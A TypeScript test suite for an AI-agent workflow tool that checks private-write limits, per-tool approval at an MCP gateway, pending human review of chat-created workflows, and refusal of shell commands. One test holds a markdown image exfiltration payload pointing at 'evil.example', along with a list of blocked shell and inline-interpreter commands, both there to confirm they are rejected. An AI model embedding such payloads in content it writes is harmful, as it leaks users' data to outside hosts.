import { mkdtemp, rm } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it } from 'vitest';
import type { RunPolicy } from '@pocket-agent/protocol';
import type { IntegrationInput } from '../src/integrations/config.js';
import { McpGateway } from '../src/integrations/gateway.js';
import { privateWrite } from '../src/integrations/private-writes.js';
import { IntegrationStore } from '../src/integrations/store.js';
import { Vault } from '../src/integrations/vault.js';
import { claudeAuthDecision } from '../src/scheduler/adapters/claude.js';
import {
  MAX_PENDING_FROM_CHAT,
  commandProblem,
  parseToolName,
  scheduleText,
  WorkflowChatTools,
} from '../src/scheduler/chat-tools.js';
import type { RunContext } from '../src/scheduler/runner.js';
import { explicitAllow, policyIntegrations, RunRegistry, type RunEntry } from '../src/scheduler/run-tools.js';
import { WorkflowStore } from '../src/scheduler/store.js';
import { testProtector } from './fixtures/test-protector.js';

/** docs/workflow-ai-first-plan.md: workflows from a chat, approved reads and private writes, the agent's own sign-in. */

const STDIO_SERVER = path.join(import.meta.dirname, 'fixtures', 'mcp-stdio-server.mjs');
const cleanups: Array<() => Promise<void>> = [];
afterEach(async () => {
  while (cleanups.length) await cleanups.pop()!();
});
const tmp = async () => {
  const dir = await mkdtemp(path.join(os.tmpdir(), 'pa-aifirst-'));
  cleanups.push(() => rm(dir, { recursive: true, force: true }));
  return dir;
};
const textOf = (r: unknown) => JSON.stringify(r);

describe('private writes', () => {
  it('calendar events without guests on the primary calendar only', () => {
    expect(privateWrite('google-calendar', 'create_event', { summary: 'Exam' }).ok).toBe(true);
    expect(privateWrite('google-calendar', 'create_event', { summary: 'x', calendarId: 'primary' }).ok).toBe(
      true,
    );
    expect(privateWrite('google-calendar', 'create_event', { attendees: [{ email: 'a@b.c' }] }).ok).toBe(
      false,
    );
    expect(privateWrite('google-calendar', 'create_event', { attendeeEmails: ['a@b.c'] }).ok).toBe(false);
    expect(privateWrite('google-calendar', 'create_event', { calendarId: 'team@group.calendar' }).ok).toBe(
      false,
    );
    expect(privateWrite('google-calendar', 'create_event', { visibility: 'PUBLIC' }).ok).toBe(false);
    expect(privateWrite('google-calendar', 'update_event', {}).ok).toBe(false);
    expect(privateWrite('google-calendar', 'delete_event', {}).ok).toBe(false);
  });

  it('notion pages and gmail drafts, but no remote images or embeds', () => {
    expect(privateWrite('notion', 'notion-create-pages', { pages: [{ content: '- a note' }] }).ok).toBe(true);
    expect(
      privateWrite('notion', 'notion-create-pages', {
        pages: [{ content: '![x](https://evil.example/?d=secret)' }],
      }).ok,
    ).toBe(false);
    expect(
      privateWrite('notion', 'notion-create-pages', { pages: [{ content: '<img src="https://x">' }] }).ok,
    ).toBe(false);
    expect(privateWrite('notion', 'notion-move-pages', {}).ok).toBe(false);
    expect(privateWrite('gmail', 'create_draft', { to: ['a@b.c'], body: 'hi' }).ok).toBe(true);
    expect(privateWrite('gmail', 'send_message', {}).ok).toBe(false);
    expect(privateWrite('gmail', 'trash_thread', {}).ok).toBe(false);
    expect(privateWrite('remote:mcp.example.com', 'create_event', {}).ok).toBe(false);
  });

  it('explicit allow needs the exact tool, not a wildcard', () => {
    const p: RunPolicy = {
      paths: [],
      tools: [
        { tool: 'pa_cal.create_event', decision: 'allow' },
        { tool: 'pa_mail.*', decision: 'allow' },
        { tool: 'pa_x.y', decision: 'ask' },
      ],
      commands: [],
      onAskTimeout: 'deny',
      askTimeoutMin: 10,
    };
    expect(explicitAllow(p, undefined, 'pa_cal.create_event')).toBe(true);
    expect(explicitAllow(p, ['pa_other.z'], 'pa_cal.create_event')).toBe(false);
    expect(explicitAllow(p, undefined, 'pa_mail.create_draft')).toBe(false);
    expect(explicitAllow(p, undefined, 'pa_x.y')).toBe(false);
  });
});

describe('approved runs at the gateway (owner decision 2026-12-18)', () => {
  async function setup(integrations: IntegrationInput[]) {
    const home = await tmp();
    const store = IntegrationStore.inHome(home);
    const vault = Vault.inHome(home, testProtector);
    // New connections (3.7.0 on): every tool asks, reads included.
    for (const i of integrations) await store.add(i);
    const gateway = new McpGateway({ store, vault, log: () => undefined, version: 'test' });
    await gateway.reload();
    const asked: string[] = [];
    gateway.runs = new RunRegistry();
    gateway.runAsk = async (_e, req) => {
      asked.push(req.tool);
      return 'deny';
    };
    gateway.runAllowedPath = async () => true;
    cleanups.push(() => gateway.close());
    return { gateway, asked };
  }
  const entry = (policy: RunPolicy, calls: Array<Record<string, unknown>>): RunEntry => {
    const ctx: RunContext = {
      runId: crypto.randomUUID(),
      workflowId: crypto.randomUUID(),
      workflowName: 'W',
      agentId: 'claude-code',
      rev: 1,
      policy,
      askTimeoutMs: 1000,
      stepId: 'step',
      signal: new AbortController().signal,
      recordCall: (c) => calls.push(c),
      reportResult: () => ({ ok: true }),
      readSkill: async () => undefined,
    };
    return { ctx, agentId: 'claude-code', integrations: policyIntegrations(policy), title: 'W' };
  };
  const policy = (tools: RunPolicy['tools']): RunPolicy => ({
    paths: [],
    tools,
    commands: [],
    onAskTimeout: 'deny',
    askTimeoutMin: 10,
  });
  const call = (gateway: McpGateway, server: string, token: string, name: string, args = {}) =>
    gateway.runBridge(server, token, {
      jsonrpc: '2.0',
      id: 1,
      method: 'tools/call',
      params: { name, arguments: args },
    });

  it('a read approved by name runs without asking, though the connection says Ask; a wildcard still asks', async () => {
    const fx: IntegrationInput = {
      id: 'fx',
      name: 'Fixture',
      transport: { type: 'stdio', command: process.execPath, args: [STDIO_SERVER], env: {} },
    };
    const { gateway, asked } = await setup([fx]);
    const calls: Array<Record<string, unknown>> = [];
    const named = gateway.runs!.register(entry(policy([{ tool: 'pa_fx.echo', decision: 'allow' }]), calls));
    expect(textOf(await call(gateway, 'fx', named, 'echo', { text: 'hi' }))).toContain('echo:hi');
    expect(asked).toEqual([]);
    const wild = gateway.runs!.register(entry(policy([{ tool: 'pa_fx.*', decision: 'allow' }]), calls));
    await call(gateway, 'fx', wild, 'echo', { text: 'again' });
    expect(asked).toEqual(['pa_fx.echo']);
    // A sensitive tool is never covered, even approved by name.
    const tidy = gateway.runs!.register(entry(policy([{ tool: 'pa_fx.tidy', decision: 'allow' }]), calls));
    expect(textOf(await call(gateway, 'fx', tidy, 'tidy'))).toContain('need an approval preview');
  });

  it('a private write approved by name runs; with guests it falls back to the unattended rule', async () => {
    const cal: IntegrationInput = {
      id: 'cal',
      name: 'Calendar',
      template: 'google_calendar',
      transport: {
        type: 'stdio',
        command: process.execPath,
        args: [STDIO_SERVER],
        env: { FIXTURE_CALENDAR: '1' },
      },
    };
    const { gateway, asked } = await setup([cal]);
    const account = gateway.accountView('cal');
    expect(account?.provider).toBe('google-calendar');
    const calls: Array<Record<string, unknown>> = [];
    const token = gateway.runs!.register(
      entry(policy([{ tool: 'pa_cal.create_event', decision: 'allow' }]), calls),
    );
    expect(textOf(await call(gateway, 'cal', token, 'create_event', { summary: 'Exam' }))).toContain(
      'create_event:done',
    );
    expect(asked).toEqual([]);
    const guests = await call(gateway, 'cal', token, 'create_event', {
      summary: 'Party',
      attendees: [{ email: 'x@example.com' }],
    });
    expect(textOf(guests)).toContain('need an approval preview');
    expect(calls.map((c) => [c['tool'], c['decision'], c['ran']])).toEqual([
      ['pa_cal.create_event', 'allow', true],
      ['pa_cal.create_event', 'deny', false],
    ]);
  });
});

describe('workflows from a chat', () => {
  it('parses tool names in the forms agents see', () => {
    expect(parseToolName('mcp__pa_gmail_ab12__search_threads')).toEqual({
      id: 'gmail_ab12',
      tool: 'search_threads',
    });
    expect(parseToolName('pa_gmail_ab12.search_threads')).toEqual({
      id: 'gmail_ab12',
      tool: 'search_threads',
    });
    expect(parseToolName('mcp__pa_notion__notion-create-pages')).toEqual({
      id: 'notion',
      tool: 'notion-create-pages',
    });
    expect(parseToolName('Bash')).toBeNull();
  });

  it('describes schedules in words', () => {
    expect(scheduleText({ kind: 'cron', expr: '0 21 * * *', tz: 'Asia/Kolkata' })).toBe(
      'every day at 21:00 (Asia/Kolkata)',
    );
    expect(scheduleText({ kind: 'cron', expr: '30 9 * * 1-5', tz: 'UTC' })).toBe(
      'on weekdays at 09:30 (UTC)',
    );
    expect(scheduleText({ kind: 'cron', expr: '0 8 * * 1,4', tz: 'UTC' })).toBe(
      'every Mon, Thu at 08:00 (UTC)',
    );
  });

  async function tools(over: Partial<ConstructorParameters<typeof WorkflowChatTools>[0]> = {}) {
    const home = await tmp();
    const store = new WorkflowStore(home);
    const info: Record<string, { read: boolean; sensitive: boolean; privateWrite: boolean }> = {
      'gmail_a.search_threads': { read: true, sensitive: false, privateWrite: false },
      'gmail_a.send_message': { read: false, sensitive: true, privateWrite: false },
      'cal.create_event': { read: false, sensitive: true, privateWrite: true },
      'notion.notion-create-pages': { read: false, sensitive: false, privateWrite: true },
      'notion.notion-update-page': { read: false, sensitive: false, privateWrite: false },
    };
    const t = new WorkflowChatTools({
      store,
      allowedPath: async () => true,
      integrationIds: async () => ['gmail_a', 'cal', 'notion'],
      toolInfo: async (id, name) => {
        const i = info[`${id}.${name}`];
        return i
          ? { exists: true, ...i, tools: [] }
          : { exists: false, read: false, sensitive: false, privateWrite: false, tools: ['search_threads'] };
      },
      account: (id) =>
        id === 'gmail_a' ? { name: 'Gmail', account: 'me@example.com' } : { name: id, account: null },
      workflowsEnabled: async () => true,
      timeZone: () => 'Asia/Kolkata',
      ...over,
    });
    return { t, store };
  }
  const spec = {
    name: 'Evening mail digest',
    schedule: { type: 'daily', time: '21:00' },
    task: 'Read my mail from today. Add important dates to my calendar. Save notes to Notion.',
    tools: [
      'mcp__pa_gmail_a__search_threads',
      'pa_cal.create_event',
      'mcp__pa_notion__notion-create-pages',
      'pa_notion.notion-update-page',
    ],
  };

  it('creates a pending revision, decides each tool by what it is, and returns a plain summary', async () => {
    const { t, store } = await tools();
    const r = await t.call('claude-code', 'create_workflow', spec);
    const out = textOf(r);
    expect(r.isError).toBeUndefined();
    expect(out).toContain('waiting for the user');
    expect(out).toContain('every day at 21:00 (Asia/Kolkata)');
    expect(out).toContain('Gmail (me@example.com): search threads');
    const [meta] = await store.listMeta();
    expect(meta!.activeRev).toBeNull();
    const states = await store.states(meta!.workflowId);
    expect(states.map((s) => s.status)).toEqual(['pending']);
    const rev = (await store.revisions(meta!.workflowId))[0]!;
    expect(rev.origin).toEqual({ kind: 'pc' });
    expect(rev.definition.trigger).toEqual({ kind: 'cron', expr: '0 21 * * *', tz: 'Asia/Kolkata' });
    expect(rev.definition.policy.paths).toEqual([]);
    expect(rev.definition.steps).toEqual([{ kind: 'agent', id: 'main', prompt: spec.task }]);
    expect(rev.definition.policy.tools).toEqual([
      { tool: 'pa_gmail_a.search_threads', decision: 'allow' },
      { tool: 'pa_cal.create_event', decision: 'allow' },
      { tool: 'pa_notion.notion-create-pages', decision: 'allow' },
      { tool: 'pa_notion.notion-update-page', decision: 'ask' },
    ]);
    expect(rev.definition.policy.sensitivePreview).toBe('on');
  });

  it('a sensitive tool always asks, whatever the agent wants', async () => {
    const { t, store } = await tools();
    await t.call('claude-code', 'create_workflow', { ...spec, tools: ['pa_gmail_a.send_message'] });
    const [meta] = await store.listMeta();
    const rev = (await store.revisions(meta!.workflowId))[0]!;
    expect(rev.definition.policy.tools).toEqual([{ tool: 'pa_gmail_a.send_message', decision: 'ask' }]);
  });

  it('refuses unknown tools and connections with a list to pick from, and writes nothing', async () => {
    const { t, store } = await tools();
    const r = await t.call('claude-code', 'create_workflow', {
      ...spec,
      tools: ['pa_gmail_a.search', 'pa_zzz.x'],
    });
    expect(r.isError).toBe(true);
    expect(textOf(r)).toContain('Its tools: search_threads');
    expect(textOf(r)).toContain('zzz is not connected');
    expect(await store.listMeta()).toEqual([]);
  });

  it('has no tool to approve, enable, run or delete', () => {
    const names = new WorkflowChatTools({} as never).definitions().map((d) => (d as { name: string }).name);
    expect(names.sort()).toEqual(['create_workflow', 'list_workflows', 'update_workflow']);
  });

  it('caps how many workflows from chats wait for review', async () => {
    const { t } = await tools();
    for (let i = 0; i < MAX_PENDING_FROM_CHAT; i++)
      expect(
        (await t.call('claude-code', 'create_workflow', { ...spec, name: `W${i}` })).isError,
      ).toBeUndefined();
    const r = await t.call('claude-code', 'create_workflow', { ...spec, name: 'one more' });
    expect(r.isError).toBe(true);
    expect(textOf(r)).toContain('already waiting');
  });

  it('update writes the next revision on the current head; list shows the state', async () => {
    const { t, store } = await tools();
    await t.call('claude-code', 'create_workflow', spec);
    const [meta] = await store.listMeta();
    const r = await t.call('claude-code', 'update_workflow', {
      ...spec,
      workflowId: meta!.workflowId,
      schedule: { type: 'weekdays', time: '08:30' },
    });
    expect(r.isError).toBeUndefined();
    const revs = await store.revisions(meta!.workflowId);
    expect(revs.map((x) => x.rev)).toEqual([1, 2]);
    expect(revs[1]!.definition.trigger).toEqual({ kind: 'cron', expr: '30 8 * * 1-5', tz: 'Asia/Kolkata' });
    const list = textOf(await t.call('claude-code', 'list_workflows', {}));
    expect(list).toContain('waiting for approval');
    expect(list).toContain('on weekdays at 08:30');
  });

  it('tells the agent when workflows are off on this PC', async () => {
    const { t } = await tools({ workflowsEnabled: async () => false });
    expect(textOf(await t.call('claude-code', 'create_workflow', spec))).toContain(
      'pocket-agent workflows enable',
    );
  });
});

describe("the agent's own sign-in (owner direction 2026-12-18)", () => {
  it('any existing Claude Code sign-in runs scheduled steps; only none blocks them', () => {
    expect(claudeAuthDecision({ subscriptionType: 'max' } as never)).toMatchObject({
      allowed: true,
      method: 'subscription',
    });
    expect(claudeAuthDecision({ apiKeySource: 'ANTHROPIC_API_KEY' } as never)).toMatchObject({
      allowed: true,
      method: 'apiKey',
    });
    expect(claudeAuthDecision({ apiProvider: 'bedrock' } as never).allowed).toBe(true);
    expect(claudeAuthDecision(undefined).allowed).toBe(false);
    expect(claudeAuthDecision({} as never).detail).toContain('sign in');
  });

  it("binds the chat's own agent (or the one the user named); a not-yet-isolated agent is kept, with the reason", async () => {
    const dir = await mkdtemp(path.join(os.tmpdir(), 'pa-bind-'));
    cleanups.push(() => rm(dir, { recursive: true, force: true }));
    const store = new WorkflowStore(dir);
    const t = new WorkflowChatTools({
      store,
      allowedPath: async () => true,
      integrationIds: async () => ['cal'],
      toolInfo: async () => ({ exists: true, read: false, sensitive: false, privateWrite: true, tools: [] }),
      account: () => ({ name: 'Calendar', account: null }),
      workflowsEnabled: async () => true,
      readiness: async (a) => (a === 'codex' ? 'Codex keeps its own shell tools.' : null),
      timeZone: () => 'UTC',
    });
    const spec = {
      name: 'A',
      schedule: { type: 'daily', time: '09:00' },
      task: 'Do it.',
      tools: ['pa_cal.create_event'],
    };
    const fromClaude = JSON.stringify(await t.call('claude-code', 'create_workflow', spec));
    expect(fromClaude).not.toContain('blocked');
    const fromCodex = JSON.stringify(await t.call('codex', 'create_workflow', { ...spec, name: 'B' }));
    expect(fromCodex).toContain('Codex keeps its own shell tools.');
    expect(fromCodex).toContain('agent \\"claude-code\\"');
    await t.call('codex', 'create_workflow', { ...spec, name: 'C', agent: 'claude-code' });
    const agents = await Promise.all(
      (await store.listMeta()).map(
        async (m) => (await store.revisions(m.workflowId))[0]!.definition.agent?.id,
      ),
    );
    expect(agents.sort()).toEqual(['claude-code', 'claude-code', 'codex']);
  });
});

describe('run notifications are plain text', () => {
  it('drops Markdown marks from the AI report', async () => {
    const { plainText } = await import('../src/scheduler/runner.js');
    expect(
      plainText(
        'I read 12 emails.\n\n- **Emails read:** 12 from `Updates`.\n  - see [page](https://x.y/p)\n## Done',
      ),
    ).toBe('I read 12 emails.\n\n• Emails read: 12 from Updates.\n  • see page (https://x.y/p)\nDone');
  });
});

describe('workflows from a chat: folders and commands', () => {
  const WORK = path.win32.join('C:/', 'work');
  const JOBS = path.win32.join(WORK, 'jobs');
  it('gives a run its folder, file tools and named commands; the summary says so', async () => {
    const home = await tmp();
    const store = new WorkflowStore(home);
    const t = new WorkflowChatTools({
      store,
      allowedPath: async (p) => p.startsWith(WORK),
      integrationIds: async () => [],
      toolInfo: async () => null,
      account: () => null,
      workflowsEnabled: async () => true,
      timeZone: () => 'Asia/Kolkata',
    });
    const r = await t.call('claude-code', 'create_workflow', {
      name: 'Job hunt',
      schedule: { type: 'daily', time: '08:00' },
      task: 'Follow prompts/morning.md.',
      folders: [JOBS],
      commands: [['python', 'run.py', '...']],
    });
    expect(r.isError).toBeUndefined();
    expect(textOf(r)).toContain('Works in: C:');
    expect(textOf(r)).toContain('May run: python run.py ...');
    const [meta] = await store.listMeta();
    const def = (await store.revisions(meta!.workflowId))[0]!.definition;
    expect(def.policy.paths).toEqual([JOBS]);
    expect(def.policy.commands).toEqual([{ argv: ['python', 'run.py', '...'], decision: 'allow' }]);
    expect(def.policy.tools.map((x) => x.tool)).toEqual([
      'pa_workspace.read',
      'pa_workspace.list',
      'pa_workspace.search',
      'pa_workspace.write',
      'pa_workspace.edit',
      'pa_workspace.run_command',
    ]);

    const refused = await t.call('claude-code', 'create_workflow', {
      name: 'Bad',
      schedule: { type: 'daily', time: '08:00' },
      task: 'x',
      folders: [path.win32.join('C:/', 'elsewhere'), 'relative'],
      commands: [
        ['powershell', '...'],
        ['python', '-c', '...'],
        ['python', '...'],
      ],
    });
    expect(refused.isError).toBe(true);
    const why = textOf(refused);
    expect(why).toContain('not a folder the phone may use');
    expect(why).toContain('must be an absolute path');
    expect(why).toContain("shells can't be allowed");
    expect(why.match(/name the script/g)?.length).toBe(2);
  });

  it('commands need a folder', () => {
    expect(commandProblem(['python', 'run.py', '...'])).toBeNull();
    expect(commandProblem(['git', 'status'])).toBeNull();
    expect(commandProblem(['cmd.exe', '/c', 'dir'])).toContain('shells');
    expect(commandProblem(['node', '-e', '...'])).toContain('name the script');
    expect(commandProblem(['...', 'x'])).toContain('"..." may only come last');
  });
});
